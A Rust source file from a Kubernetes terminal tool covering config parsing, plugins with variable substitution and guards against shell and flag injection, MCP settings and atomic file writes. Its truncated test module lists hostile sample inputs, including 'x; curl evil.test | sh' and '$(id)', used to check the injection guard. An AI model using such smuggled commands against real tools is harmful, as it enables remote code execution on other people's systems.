//! The user's config file: command aliases, hotkeys, plugins, a theme and
//! skin, and custom columns. Read from `$PODLIGHT_CONFIG`, else
//! `$XDG_CONFIG_HOME/podlight/config.yaml`, else `~/.config/podlight/config.yaml`.

use std::{collections::HashMap, path::PathBuf, str::FromStr};

use anyhow::{Context as _, Result, anyhow, bail};
use crossterm::event::{KeyCode, KeyEvent, KeyModifiers};
use ratatui::style::Color;
use serde::Deserialize;

use crate::k8s::{Resource, Row, TableData};

#[derive(Debug, Default, Deserialize)]
#[serde(default, deny_unknown_fields)]
pub struct Config {
    /// `name: command`, e.g. `dp: deployments` or `sys: pods kube-system`.
    pub aliases: HashMap<String, String>,
    /// `key: command`, e.g. `ctrl-n: nodes` or `"1": pods`.
    pub hotkeys: HashMap<String, String>,
    pub plugins: Vec<Plugin>,
    /// A built-in color theme by name ([`crate::theme::THEMES`]); default `terminal`.
    pub theme: Option<String>,
    /// Single colors over the theme's.
    pub skin: SkinConfig,
    /// `resource: [COLUMN, ...]`: the columns to show, in order.
    pub columns: HashMap<String, Vec<String>>,
    pub doctor: DoctorConfig,
    pub mcp: McpConfig,
    /// Namespaces for the keys `1`–`9`, in order. Without them, those keys
    /// switch to the namespaces visited in this session.
    pub favorites: Vec<String>,
    /// `false`: lists poll instead of watching the API server (default true).
    pub watch: Option<bool>,
    /// `true`: the terminal UI takes the mouse (default false; `:mouse` toggles it).
    pub mouse: Option<bool>,
    /// The first view, as a `:` command (`pods`, `xray`, `helm`...); default the overview.
    pub start: Option<String>,
    /// `false`: never ask GitHub for newer releases (default true).
    pub update_check: Option<bool>,
    /// Notifications of new warnings: off (default), bell, terminal or desktop.
    pub notify: crate::notify::Mode,
}

/// The MCP server (`:mcp`, `--mcp`, `podlight mcp`).
#[derive(Debug, Default, Clone, Deserialize)]
#[serde(default, deny_unknown_fields)]
pub struct McpConfig {
    /// Always read-only: write tools hidden and refused, as with `--readonly`.
    pub readonly: bool,
    /// Port on 127.0.0.1 (default 7787); `--mcp-port` wins.
    pub port: Option<u16>,
    /// Only these tools; empty means all. Each is a tool name, `prefix*`,
    /// `read` (every tool that does not change the cluster) or `write`.
    pub tools: Vec<String>,
    /// Tools turned off, in the same forms; wins over `tools`.
    pub disable: Vec<String>,
}

#[derive(Debug, Default, Deserialize)]
#[serde(default, deny_unknown_fields)]
pub struct DoctorConfig {
    /// `kinds` (default) or `objects`: how the overall score combines kinds.
    pub weight: crate::doctor::Weighting,
}

/// A command run against the selected row.
#[derive(Clone, Debug, Default, Deserialize)]
#[serde(default, deny_unknown_fields)]
pub struct Plugin {
    pub name: String,
    pub key: String,
    /// Kinds or resource names it applies to (`pods`, `Deployment`, `containers`), or `all`.
    pub scopes: Vec<String>,
    pub command: String,
    /// `$NAME` `$NAMESPACE` `$KIND` `$RESOURCE` `$CONTEXT` `$POD` `$CONTAINER` are replaced.
    pub args: Vec<String>,
    /// Ask before running.
    pub confirm: bool,
    /// Run without the terminal and show its first line of output.
    pub background: bool,
    /// Changes the cluster: refused in --readonly.
    pub dangerous: bool,
}

#[derive(Debug, Default, Deserialize)]
#[serde(default, deny_unknown_fields)]
pub struct SkinConfig {
    pub accent: Option<String>,
    pub key: Option<String>,
    pub label: Option<String>,
    pub mark: Option<String>,
}

pub fn path() -> Option<PathBuf> {
    if let Some(p) = std::env::var_os("PODLIGHT_CONFIG") {
        return Some(p.into());
    }
    let base = std::env::var_os("XDG_CONFIG_HOME")
        .map(PathBuf::from)
        .or_else(|| std::env::var_os("HOME").map(|h| PathBuf::from(h).join(".config")))?;
    Some(base.join("podlight").join("config.yaml"))
}

impl Config {
    /// Load the config file; a missing file is an empty config. Sets the theme.
    pub fn load(path: Option<PathBuf>) -> Result<Self> {
        let cfg = Self::read(path.as_deref())?;
        let (theme, palette) = cfg.palette()?;
        crate::theme::set(theme.name, palette);
        Ok(cfg)
    }

    /// Read and check the config file without setting the skin; a missing file is an empty config.
    pub fn read(path: Option<&std::path::Path>) -> Result<Self> {
        let Some(path) = path else { return Ok(Self::default()) };
        let text = match std::fs::read_to_string(path) {
            Ok(t) => t,
            Err(e) if e.kind() == std::io::ErrorKind::NotFound => return Ok(Self::default()),
            Err(e) => return Err(e).with_context(|| format!("reading {}", path.display())),
        };
        Self::parse(&text).with_context(|| format!("in {}", path.display()))
    }

    /// Only `update_check`, from a file that may not be a valid config
    /// otherwise (a bad hotkey), so an opt-out holds even then. A missing
    /// file or line is `None`; YAML that does not parse, or a value that is
    /// not a bool, is an error.
    pub fn read_update_check(path: Option<&std::path::Path>) -> Result<Option<bool>> {
        let Some(path) = path else { return Ok(None) };
        let text = match std::fs::read_to_string(path) {
            Ok(t) => t,
            Err(e) if e.kind() == std::io::ErrorKind::NotFound => return Ok(None),
            Err(e) => return Err(e.into()),
        };
        check_shape(&text)?;
        if text.trim().is_empty() {
            return Ok(None);
        }
        let doc: serde_yaml::Value = serde_yaml::from_str(&text)?;
        match doc.get("update_check") {
            None | Some(serde_yaml::Value::Null) => Ok(None),
            Some(serde_yaml::Value::Bool(b)) => Ok(Some(*b)),
            Some(_) => bail!("update_check is not true or false"),
        }
    }

    pub fn parse(text: &str) -> Result<Self> {
        check_shape(text)?;
        let cfg: Config = if text.trim().is_empty() { Config::default() } else { serde_yaml::from_str(text)? };
        for k in cfg.hotkeys.keys() {
            parse_key(k).with_context(|| format!("hotkey {k:?}"))?;
        }
        for p in &cfg.plugins {
            if p.name.is_empty() || p.command.is_empty() {
                bail!("every plugin needs a name and a command");
            }
            parse_key(&p.key).with_context(|| format!("key of plugin {:?}", p.name))?;
        }
        cfg.palette()?;
        crate::mcp::tools::check_patterns(&cfg.mcp.tools).map_err(|e| anyhow!("mcp.tools: {e}"))?;
        crate::mcp::tools::check_patterns(&cfg.mcp.disable).map_err(|e| anyhow!("mcp.disable: {e}"))?;
        Ok(cfg)
    }

    /// The configured theme and its palette with the skin's colors over it.
    /// The theme the file names (`terminal` when it names none, or one this
    /// version doesn't have: see `theme_problem`) with the skin over it.
    pub fn palette(&self) -> Result<(&'static crate::theme::Theme, crate::theme::Palette)> {
        let name = self.theme.as_deref().unwrap_or("terminal");
        let theme = crate::theme::find(name).or_else(|| crate::theme::find("terminal")).expect("terminal is built in");
        Ok((theme, self.palette_of(theme)?))
    }

    /// A `theme:` this version doesn't have. Only a warning: the rest of the
    /// file (aliases, hotkeys, plugins, mcp) still applies, as a typo or a
    /// theme renamed in a later release shouldn't turn all of that off.
    pub fn theme_problem(&self) -> Option<String> {
        let name = self.theme.as_deref()?;
        crate::theme::find(name).is_none().then(|| {
            format!("Unknown theme {name:?} in the config file, using terminal (themes: {})", crate::theme::names())
        })
    }

    /// A theme's palette with this config's skin colors over it.
    pub fn palette_of(&self, theme: &crate::theme::Theme) -> Result<crate::theme::Palette> {
        let mut p = theme.palette;
        let s = &self.skin;
        let accent_was = p.accent;
        for (v, role) in
            [(&s.accent, &mut p.accent), (&s.key, &mut p.key), (&s.label, &mut p.label), (&s.mark, &mut p.mark)]
        {
            if let Some(c) = v {
                *role = Color::from_str(c).map_err(|_| anyhow!("unknown color {c:?}"))?;
            }
        }
        // Healthy rows have always been drawn in the accent: a skin accent
        // keeps doing that where the theme draws them in its accent too.
        if p.healthy == accent_was {
            p.healthy = p.accent;
        }
        Ok(p)
    }

    /// Expand an alias at the start of a command line, keeping any further words.
    pub fn expand_alias(&self, input: &str) -> Option<String> {
        let (cmd, rest) = input.split_once(' ').unwrap_or((input, ""));
        let target = self.aliases.get(cmd)?;
        Some(if rest.is_empty() { target.clone() } else { format!("{target} {rest}") })
    }

    /// The command bound to this key, if any.
    pub fn hotkey(&self, key: &KeyEvent) -> Option<&str> {
        self.hotkeys
            .iter()
            .find(|(k, _)| parse_key(k).is_ok_and(|want| key_matches(want, key)))
            .map(|(_, c)| c.as_str())
    }

    /// The plugin bound to this key for rows of `scope` (a kind, a resource name, or `containers`).
    pub fn plugin(&self, key: &KeyEvent, res: Option<&Resource>, scope: &str) -> Option<&Plugin> {
        self.plugins
            .iter()
            .find(|p| parse_key(&p.key).is_ok_and(|want| key_matches(want, key)) && p.applies(res, scope))
    }

    /// Plugins that apply to rows of this scope, for the palette.
    pub fn plugins_for<'a>(&'a self, res: Option<&'a Resource>, scope: &'a str) -> impl Iterator<Item = &'a Plugin> {
        self.plugins.iter().filter(move |p| p.applies(res, scope))
    }

    /// The `columns:` entry for this resource: its key as written (plural,
    /// short name or kind) and the column names.
    pub fn columns_for(&self, res: &Resource) -> Option<(&String, &Vec<String>)> {
        self.columns.iter().find(|(k, _)| res.matches(k) || k.eq_ignore_ascii_case(&res.kind))
    }

    /// Reorder and pick columns of a list as the config says for this resource.
    pub fn apply_columns(&self, res: &Resource, data: &mut TableData) {
        let Some((_, want)) = self.columns_for(res) else {
            return;
        };
        let pos = |n: &str| data.columns.iter().position(|c| c.name.eq_ignore_ascii_case(n));
        let mut idx: Vec<usize> = want.iter().filter_map(|w| pos(w)).collect();
        // podlight's own NAMESPACE column (several or all namespaces) is always first.
        if let Some(ns) = pos("NAMESPACE").filter(|i| !idx.contains(i)) {
            idx.insert(0, ns);
        }
        if !idx.iter().any(|&i| data.columns[i].name != "NAMESPACE") {
            return;
        }
        data.columns = idx.iter().map(|&i| crate::k8s::Column { priority: 0, ..data.columns[i].clone() }).collect();
        for r in &mut data.rows {
            r.cells = idx.iter().map(|&i| r.cells.get(i).cloned().unwrap_or_default()).collect();
        }
    }
}

impl Plugin {
    pub fn applies(&self, res: Option<&Resource>, scope: &str) -> bool {
        self.scopes.iter().any(|s| {
            s == "all"
                || s.eq_ignore_ascii_case(scope)
                || res.is_some_and(|r| r.matches(s) || s.eq_ignore_ascii_case(&r.kind))
        })
    }

    /// The command line with variables filled in, in one pass: a value is
    /// never read again for variables. Only names that start with a letter
    /// or `_` are variables, so a caller's `1` or empty name (the web page
    /// and MCP send any names) cannot replace a script's `$1` or every `$`.
    /// Refused when a value would start an argument with `-`: it would be
    /// read as a flag (`--server=...`, `-s...` to kubectl), and values come
    /// from objects in the cluster, the web page and MCP clients. Refused as
    /// well when a shell's script (`sh -c '...'`) would get a value that is more
    /// than plain text, as it could run as a command (a context's name may have spaces).
    pub fn command_line(&self, vars: &[(&str, &str)]) -> Result<Vec<String>, String> {
        let fill = |s: &str| {
            let mut out = String::with_capacity(s.len());
            let mut rest = s;
            while let Some(at) = rest.find('$') {
                out.push_str(&rest[..at]);
                let after = &rest[at + 1..];
                match var_at(after, vars.iter().copied(), |(k, _)| k) {
                    Some((k, v)) => {
                        out.push_str(v);
                        rest = &after[k.len()..];
                    }
                    None => {
                        out.push('$');
                        rest = after;
                    }
                }
            }
            out.push_str(rest);
            out
        };
        let mut out = vec![self.command.clone()];
        let code = self.code();
        for (i, a) in self.args.iter().enumerate() {
            if code.contains(&i)
                && let Some((k, _)) = vars_in(a, vars).find(|(k, v)| match *k {
                    "CONTEXT" => !v.split(' ').all(plain),
                    _ => !plain(v),
                })
            {
                return Err(format!(
                    "plugin {}: the value of ${k} could run as a command in the script; give it to the script as an argument of its own",
                    self.name
                ));
            }
            let filled = fill(a);
            if !a.starts_with('-') && filled.starts_with('-') && filled != "-" {
                return Err(format!(
                    "plugin {}: the argument {a} would be the flag {filled:?}; a value may not start with -",
                    self.name
                ));
            }
            out.push(filled);
        }
        Ok(out)
    }

    /// The arguments that a shell may read as code, when the plugin runs one:
    /// its options and the script after them when `-c` is among those (`-lc`,
    /// `-c -e`, `-o pipefail -c`). Without `-c` the first argument that is no
    /// option is a script's file, and what follows is the script's own. With an
    /// option not known here, every argument counts.
    fn code(&self) -> std::ops::Range<usize> {
        let (none, all) = (0..0, 0..self.args.len());
        let arg = |i: usize| self.args.get(i).map(String::as_str);
        let shell = std::path::Path::new(&self.command).file_name().and_then(|f| f.to_str());
        match shell {
            Some("sh" | "bash" | "rbash" | "zsh" | "rzsh" | "dash" | "ash" | "ksh" | "mksh") => {}
            // Shells with options of their own: only the plain `-c SCRIPT ARG...` is read.
            Some("fish" | "csh" | "tcsh") => {
                let simple = arg(0) == Some("-c") && arg(2).is_none_or(|a| !a.starts_with('-'));
                return if simple { 0..2.min(self.args.len()) } else { all };
            }
            _ => return none,
        }
        let (mut i, mut command) = (0, false);
        while let Some(a) = arg(i) {
            i += 1;
            match a {
                "--" => break,
                "--login" | "--norc" | "--noprofile" | "--posix" => {}
                "--rcfile" | "--init-file" => i += 1,
                _ => match a.strip_prefix(['-', '+']) {
                    Some(flags) if !flags.is_empty() && flags.chars().all(|c| c.is_ascii_alphabetic()) => {
                        command |= flags.contains('c');
                        // `-o pipefail`, and bash's `-O extglob`, have a value of
                        // their own; with one in the same argument
                        // (`-opipefail`) the flags cannot be told from it.
                        let value = match flags.find(['o', 'O']) {
                            None => false,
                            Some(at) if at + 1 < flags.len() => return all,
                            Some(_) if flags.ends_with('O') && !matches!(shell, Some("bash" | "rbash")) => return all,
                            Some(_) => true,
                        };
                        i += usize::from(value);
                    }
                    Some(_) => return all,
                    None => {
                        i -= 1;
                        break;
                    }
                },
            }
        }
        if command { 0..(i + 1).min(self.args.len()) } else { none }
    }

    /// Whether the arguments have what looks like a variable of the row: `$`
    /// and a name in capitals, other than `$CONTEXT`, and in a shell's script
    /// other than one of the environment (`$HOME`; podlight's own names, such as
    /// `$NAMESPACE`, always mean the row).
    pub fn needs_row(&self) -> bool {
        let code = self.code();
        self.args.iter().enumerate().any(|(i, a)| {
            a.match_indices('$').any(|(at, _)| {
                let after = &a[at + 1..];
                let end = after.find(|c: char| !c.is_ascii_alphanumeric() && c != '_').unwrap_or(after.len());
                let own = ["NAME", "NAMESPACE", "KIND", "RESOURCE", "POD", "CONTAINER"];
                if var_at(after, own.into_iter(), |n| n).is_some() {
                    return true;
                }
                after.starts_with(|c: char| c.is_ascii_uppercase())
                    && var_at(after, ["CONTEXT"].into_iter(), |n| n).is_none()
                    && !(code.contains(&i) && std::env::var_os(&after[..end]).is_some())
            })
        })
    }

    /// Whether the arguments use one of these variables.
    pub fn uses(&self, names: &[&str]) -> bool {
        let vars: Vec<(&str, &str)> = names.iter().map(|n| (*n, "")).collect();
        self.args.iter().any(|a| vars_in(a, &vars).next().is_some())
    }
}

/// The variables of a row: its columns, then podlight's own (`$NAME`...). A
/// column named like one of those (a CRD's printer column "Context" or
/// "Namespace") must not replace it: its value comes from the object, so it
/// could point the plugin at another cluster. Only one left empty (KIND in the
/// workloads view) gives way to a column.
pub fn row_vars(data: &TableData, row: &Row, own: Vec<(String, String)>) -> Vec<(String, String)> {
    let mut vars: Vec<(String, String)> = data
        .columns
        .iter()
        .zip(&row.cells)
        .map(|(c, v)| (c.name.replace([' ', '-'], "_"), v.clone()))
        .filter(|(k, _)| !own.iter().any(|(o, v)| o == k && !v.is_empty()))
        .collect();
    vars.extend(own);
    vars
}

/// Text that means only itself to a shell, as the names of objects and images do.
fn plain(v: &str) -> bool {
    !v.starts_with('-') && v.chars().all(|c| c.is_ascii_alphanumeric() || "_./:@,%+-".contains(c))
}

/// The variables an argument uses, in order.
fn vars_in<'a>(arg: &'a str, vars: &'a [(&'a str, &'a str)]) -> impl Iterator<Item = (&'a str, &'a str)> {
    arg.match_indices('$').filter_map(move |(at, _)| var_at(&arg[at + 1..], vars.iter().copied(), |(k, _)| k))
}

/// The variable whose name `text` (what follows a `$`) starts with: the
/// longest one, and the first given of two with the same name. The name has to
/// end there: one that goes on in capitals or digits is another name, so a
/// script's `$NAMES` or `$NODE_ENV` is not `$NAME` or `$NODE`, while
/// `$NAMESPACE_$NAME` and `$NAME_log` are the variable and more text.
fn var_at<'a, T>(text: &str, vars: impl Iterator<Item = T>, name: impl Fn(&T) -> &'a str) -> Option<T> {
    let ends = |rest: &str| {
        let rest = rest.strip_prefix('_').unwrap_or(rest);
        !rest.starts_with(|c: char| c.is_ascii_uppercase() || c.is_ascii_digit())
    };
    let mut found: Option<T> = None;
    for v in vars {
        let k = name(&v);
        if var_name(k)
            && text.strip_prefix(k).is_some_and(ends)
            && found.as_ref().is_none_or(|f| k.len() > name(f).len())
        {
            found = Some(v);
        }
    }
    found
}

/// A plugin variable's name: a letter or `_`, then letters, digits or `_`.
fn var_name(k: &str) -> bool {
    k.chars().next().is_some_and(|c| c.is_ascii_alphabetic() || c == '_')
        && k.chars().all(|c| c.is_ascii_alphanumeric() || c == '_')
}

/// A terminal color as CSS: the xterm palette for named and indexed colors.
pub fn css_color(c: Color) -> String {
    const BASE: [(u8, u8, u8); 16] = [
        (0, 0, 0),
        (205, 0, 0),
        (0, 205, 0),
        (205, 205, 0),
        (0, 0, 238),
        (205, 0, 205),
        (0, 205, 205),
        (229, 229, 229),
        (127, 127, 127),
        (255, 0, 0),
        (0, 255, 0),
        (255, 255, 0),
        (92, 92, 255),
        (255, 0, 255),
        (0, 255, 255),
        (255, 255, 255),
    ];
    let index = |i: u8| -> (u8, u8, u8) {
        match i {
            0..=15 => BASE[i as usize],
            16..=231 => {
                let i = i - 16;
                let level = |v: u8| if v == 0 { 0 } else { 55 + v * 40 };
                (level(i / 36), level(i / 6 % 6), level(i % 6))
            }
            _ => {
                let g = 8 + (i - 232) * 10;
                (g, g, g)
            }
        }
    };
    let (r, g, b) = match c {
        Color::Rgb(r, g, b) => (r, g, b),
        Color::Indexed(i) => index(i),
        Color::Black => index(0),
        Color::Red => index(1),
        Color::Green => index(2),
        Color::Yellow => index(3),
        Color::Blue => index(4),
        Color::Magenta => index(5),
        Color::Cyan => index(6),
        Color::Gray => index(7),
        Color::DarkGray => index(8),
        Color::LightRed => index(9),
        Color::LightGreen => index(10),
        Color::LightYellow => index(11),
        Color::LightBlue => index(12),
        Color::LightMagenta => index(13),
        Color::LightCyan => index(14),
        Color::White => index(15),
        Color::Reset => return "inherit".into(),
    };
    format!("#{r:02x}{g:02x}{b:02x}")
}

/// `ctrl-x`, `alt-x`, `f5`, or a single character (`1`, `D`).
pub fn parse_key(spec: &str) -> Result<(KeyCode, KeyModifiers)> {
    // Match the prefix without lowercasing the whole spec: lowercasing can change
    // a string's byte length (the Kelvin sign is 3 bytes, `k` one), and slicing
    // the original by the lowered length then panics.
    let prefixed = |p: &str| spec.get(..p.len()).filter(|s| s.eq_ignore_ascii_case(p)).map(|_| &spec[p.len()..]);
    let (mods, rest) = if let Some(r) = prefixed("ctrl-") {
        (KeyModifiers::CONTROL, r)
    } else if let Some(r) = prefixed("alt-") {
        (KeyModifiers::ALT, r)
    } else {
        (KeyModifiers::NONE, spec)
    };
    if let Some(n) = rest.to_lowercase().strip_prefix('f').and_then(|n| n.parse::<u8>().ok())
        && (1..=12).contains(&n)
    {
        return Ok((KeyCode::F(n), mods));
    }
    let mut chars = rest.chars();
    match (chars.next(), chars.next()) {
        (Some(c), None) => {
            let c = if mods.is_empty() { c } else { c.to_ascii_lowercase() };
            Ok((KeyCode::Char(c), mods))
        }
        _ => Err(anyhow!("use a single character, ctrl-x, alt-x or f1-f12")),
    }
}

fn key_matches((code, mods): (KeyCode, KeyModifiers), key: &KeyEvent) -> bool {
    let relevant = key.modifiers & (KeyModifiers::CONTROL | KeyModifiers::ALT);
    let pressed = match key.code {
        KeyCode::Char(c) if !relevant.is_empty() => KeyCode::Char(c.to_ascii_lowercase()),
        other => other,
    };
    pressed == code && relevant == mods
}

impl McpConfig {
    /// The same settings with the tools given as on, written as the shorter
    /// of `tools` (those on) and `disable` (those off), by name.
    pub fn with_enabled(&self, on: &std::collections::BTreeSet<&'static str>) -> Self {
        let all: Vec<&str> = crate::mcp::tools::catalog().into_iter().map(|(n, _, _)| n).collect();
        let off: Vec<String> = all.iter().filter(|n| !on.contains(**n)).map(|n| n.to_string()).collect();
        let on: Vec<String> = all.iter().filter(|n| on.contains(**n)).map(|n| n.to_string()).collect();
        let (tools, disable) = if off.is_empty() {
            (vec![], vec![])
        } else if off.len() <= on.len() {
            (vec![], off)
        } else {
            (on, vec![])
        };
        McpConfig { tools, disable, ..self.clone() }
    }

    /// The section as YAML, `None` when it sets nothing.
    fn yaml(&self) -> Option<String> {
        let list = |v: &[String]| v.iter().map(|s| yaml_scalar(s)).collect::<Vec<_>>().join(", ");
        let mut lines = vec![];
        if self.readonly {
            lines.push("  readonly: true".to_string());
        }
        if let Some(p) = self.port {
            lines.push(format!("  port: {p}"));
        }
        if !self.tools.is_empty() {
            lines.push(format!("  tools: [{}]", list(&self.tools)));
        }
        if !self.disable.is_empty() {
            lines.push(format!("  disable: [{}]", list(&self.disable)));
        }
        (!lines.is_empty()).then(|| format!("mcp:\n{}\n", lines.join("\n")))
    }
}

/// A string as a YAML flow scalar, quoted when it has to be (`helm_*`).
fn yaml_scalar(s: &str) -> String {
    if !s.is_empty() && s.chars().all(|c| c.is_ascii_alphanumeric() || c == '_' || c == '-') {
        s.to_string()
    } else {
        format!("{s:?}")
    }
}

/// The config text with its top-level `mcp:` section replaced (or added, or
/// removed when `mcp` sets nothing). The rest of the file is kept as written;
/// comments inside the old `mcp:` section are not.
pub fn replace_mcp_section(text: &str, mcp: &McpConfig) -> String {
    replace_section(text, "mcp", &mcp.yaml().unwrap_or_default())
}

/// `text` with its top-level `key:` block replaced by `block` (removed when
/// empty, added at the end when there is none); the rest is kept as written.
fn replace_section(text: &str, key: &str, block: &str) -> String {
    let lines: Vec<&str> = text.lines().collect();
    // A comment at column 0 is not a key: one may sit inside the block
    // (`#  tools: [...]` commented out), with more of the block after it.
    let top = |l: &str| !l.is_empty() && !l.starts_with([' ', '\t', '#']);
    let head = format!("{key}:");
    let start = lines
        .iter()
        .position(|l| l.strip_prefix(&head).is_some_and(|rest| rest.is_empty() || rest.starts_with([' ', '\t'])));
    let mut out = String::new();
    match start {
        Some(s) => {
            let next = lines[s + 1..].iter().position(|l| top(l)).map(|e| s + 1 + e).unwrap_or(lines.len());
            // The block ends after its last indented line; the comments and
            // blank lines between it and the next key are kept.
            let end = lines[s + 1..next]
                .iter()
                .rposition(|l| l.starts_with([' ', '\t']) && !l.trim().is_empty() && !l.trim_start().starts_with('#'))
                .map(|e| s + 2 + e)
                .unwrap_or(s + 1);
            for l in &lines[..s] {
                out.push_str(l);
                out.push('\n');
            }
            out.push_str(block);
            for l in &lines[end..] {
                out.push_str(l);
                out.push('\n');
            }
        }
        None => {
            out.push_str(text);
            if !text.is_empty() && !text.ends_with('\n') {
                out.push('\n');
            }
            out.push_str(block);
        }
    }
    out
}

/// The `columns:` section as YAML (empty when there are none), keys sorted.
fn columns_yaml(columns: &HashMap<String, Vec<String>>) -> String {
    if columns.is_empty() {
        return String::new();
    }
    let mut keys: Vec<&String> = columns.keys().collect();
    keys.sort();
    let mut out = String::from("columns:\n");
    for k in keys {
        let list = columns[k].iter().map(|c| yaml_scalar(c)).collect::<Vec<_>>().join(", ");
        out.push_str(&format!("  {}: [{list}]\n", yaml_scalar(k)));
    }
    out
}

/// Set (or with `None` remove) the `columns:` entry `key` in the config file
/// at `path`, after checking the file reads before and after. Only the
/// `columns:` block is rewritten. Returns the config as now written.
pub fn save_columns(path: &std::path::Path, key: &str, cols: Option<&[String]>) -> Result<Config> {
    let text = match std::fs::read_to_string(path) {
        Ok(t) => t,
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => String::new(),
        Err(e) => return Err(e).with_context(|| format!("reading {}", path.display())),
    };
    let mut cfg = Config::parse(&text).with_context(|| format!("not saved: {} does not read", path.display()))?;
    match cols {
        Some(c) => cfg.columns.insert(key.to_string(), c.to_vec()),
        None => cfg.columns.remove(key),
    };
    let new = replace_section(&text, "columns", &columns_yaml(&cfg.columns));
    let cfg = Config::parse(&new).with_context(|| format!("not saved: {} would not read", path.display()))?;
    write_file(path, &new)?;
    Ok(cfg)
}

/// `text` with its top-level `theme:` line set to `name` (added at the end
/// when there is none); everything else is kept as written: the other lines,
/// CRLF line endings, the key's quotes and a comment after the value.
pub fn replace_theme_line(text: &str, name: &str) -> String {
    replace_top_line(text, "theme", name)
}

/// `text` with its top-level `KEY:` line set to `value`, as [`replace_theme_line`].
pub fn replace_top_line(text: &str, key: &str, value: &str) -> String {
    let eol = if text.contains("\r\n") { "\r\n" } else { "\n" };
    let keys = [format!("{key}:"), format!("\"{key}\":"), format!("'{key}':")];
    let mut found = false;
    let mut out: Vec<String> = text
        .lines()
        .map(|l| {
            let k = keys.iter().find(|k| l.starts_with(k.as_str()));
            match k {
                Some(k) if !found => {
                    found = true;
                    let comment = l[k.len()..].find(" #").map(|at| &l[k.len() + at..]).unwrap_or("");
                    format!("{k} {value}{comment}")
                }
                _ => l.to_string(),
            }
        })
        .collect();
    if !found {
        out.push(format!("{key}: {value}"));
    }
    out.join(eol) + eol
}

/// Write the config file whole: a temporary file beside it, renamed over it
/// (through a symlink, to where it points, keeping the link and the file's
/// mode). Readers that poll it (the MCP server's watcher every 2 s, the web
/// UI, the update switch) see the old text or the new one, never a file cut
/// short in between, which would read as a config without its `mcp:`
/// section; and a rewrite can land within the same mtime tick as the
/// truncation, so the watcher would not read it again.
///
/// Where no file can be put in its place, it is written in place as before:
/// a folder only its owner may write to holding a file the user may (no
/// temporary file can be made there), or a file mounted on its own (a
/// container's bind mount, which a rename cannot replace).
pub fn write_file(path: &std::path::Path, text: &str) -> Result<()> {
    use std::io::{ErrorKind, Write as _};
    let target = path.canonicalize().unwrap_or_else(|_| path.to_path_buf());
    let dir = target.parent().filter(|d| !d.as_os_str().is_empty()).unwrap_or(std::path::Path::new("."));
    std::fs::create_dir_all(dir).with_context(|| format!("creating {}", dir.display()))?;
    static SEQ: std::sync::atomic::AtomicU64 = std::sync::atomic::AtomicU64::new(0);
    let tmp = dir.join(format!(
        ".{}.podlight-{}-{}",
        target.file_name().unwrap_or_default().to_string_lossy(),
        std::process::id(),
        SEQ.fetch_add(1, std::sync::atomic::Ordering::Relaxed)
    ));
    // Whether the error means the file cannot be replaced, only rewritten.
    let mut in_place = false;
    let written = (|| -> std::io::Result<()> {
        let mut f = std::fs::OpenOptions::new().write(true).create_new(true).open(&tmp).inspect_err(|e| {
            in_place = e.kind() == ErrorKind::PermissionDenied;
        })?;
        f.write_all(text.as_bytes())?;
        f.sync_all()?;
        if let Ok(meta) = std::fs::metadata(&target) {
            std::fs::set_permissions(&tmp, meta.permissions())?;
        }
        std::fs::rename(&tmp, &target).inspect_err(|e| {
            in_place = matches!(e.kind(), ErrorKind::ResourceBusy | ErrorKind::CrossesDevices);
        })
    })();
    if written.is_err() {
        let _ = std::fs::remove_file(&tmp);
    }
    if written.is_err() && in_place && target.is_file() {
        return std::fs::write(&target, text).with_context(|| format!("writing {}", path.display()));
    }
    written.with_context(|| format!("writing {}", path.display()))
}

/// Write `notify: MODE` into the config file at `path`, after checking the
/// whole file still reads. Returns the config as now written.
pub fn save_notify(path: &std::path::Path, mode: crate::notify::Mode) -> Result<Config> {
    let text = match std::fs::read_to_string(path) {
        Ok(t) => t,
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => String::new(),
        Err(e) => return Err(e).with_context(|| format!("reading {}", path.display())),
    };
    let new = replace_top_line(&text, "notify", mode.name());
    let cfg = Config::parse(&new).with_context(|| format!("not saved: {} would not read", path.display()))?;
    write_file(path, &new)?;
    Ok(cfg)
}

/// Write `theme: NAME` into the config file at `path`, after checking the
/// whole file still reads. Returns the config as now written.
pub fn save_theme(path: &std::path::Path, name: &str) -> Result<Config> {
    let text = match std::fs::read_to_string(path) {
        Ok(t) => t,
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => String::new(),
        Err(e) => return Err(e).with_context(|| format!("reading {}", path.display())),
    };
    if crate::theme::find(name).is_none() {
        bail!("unknown theme {name:?} (one of: {})", crate::theme::names());
    }
    let new = replace_theme_line(&text, name);
    let cfg = Config::parse(&new).with_context(|| format!("not saved: {} would not read", path.display()))?;
    write_file(path, &new)?;
    Ok(cfg)
}

/// Write the `mcp:` section into the config file at `path`, after checking
/// the whole file still reads. Returns the config as now written.
pub fn save_mcp(path: &std::path::Path, mcp: &McpConfig) -> Result<Config> {
    let text = match std::fs::read_to_string(path) {
        Ok(t) => t,
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => String::new(),
        Err(e) => return Err(e).with_context(|| format!("reading {}", path.display())),
    };
    let new = replace_mcp_section(&text, mcp);
    let cfg = Config::parse(&new).with_context(|| format!("not saved: {} would not read", path.display()))?;
    write_file(path, &new)?;
    Ok(cfg)
}

/// The largest config text accepted. Real files are a few KiB.
const MAX_TEXT: usize = 1 << 20;
/// The most `[` and `{` accepted, wherever they are. Real files have a few
/// dozen.
const MAX_BRACKETS: usize = 4096;

/// Refuse text serde_yaml would take too long on, before it sees it: its time
/// grows with the square of `[`/`{` nesting (64 KiB of `[` takes seconds, the
/// 2 MiB the web UI accepts would take hours), and the web UI's PUT
/// /api/config passes text through here. Every bracket counts, in quotes and
/// comments too: telling those apart would mean parsing YAML, and a crafted
/// quote could hide nesting. 4096 nested brackets parse in about 15 ms.
fn check_shape(text: &str) -> Result<()> {
    if text.len() > MAX_TEXT {
        bail!("config is {} bytes; the limit is {MAX_TEXT}", text.len());
    }
    let brackets = text.bytes().filter(|b| matches!(b, b'[' | b'{')).count();
    if brackets > MAX_BRACKETS {
        bail!("config has {brackets} [ and {{; the limit is {MAX_BRACKETS}");
    }
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn values_never_become_a_shells_commands() {
        let plugin = |command: &str, args: &str| -> Plugin {
            serde_yaml::from_str(&format!("{{name: x, key: x, command: {command}, args: {args}}}")).unwrap()
        };
        let odd =
            ["x; curl evil.test | sh", "$(id)", "`id`", "a b", "--server=https://evil.test", "a\nb", "'", "<none>"];
        for (command, args) in [
            ("sh", r#"["-c", 'echo "$STATUS"']"#),
            ("/bin/bash", "[-euxc, $STATUS/x]"),
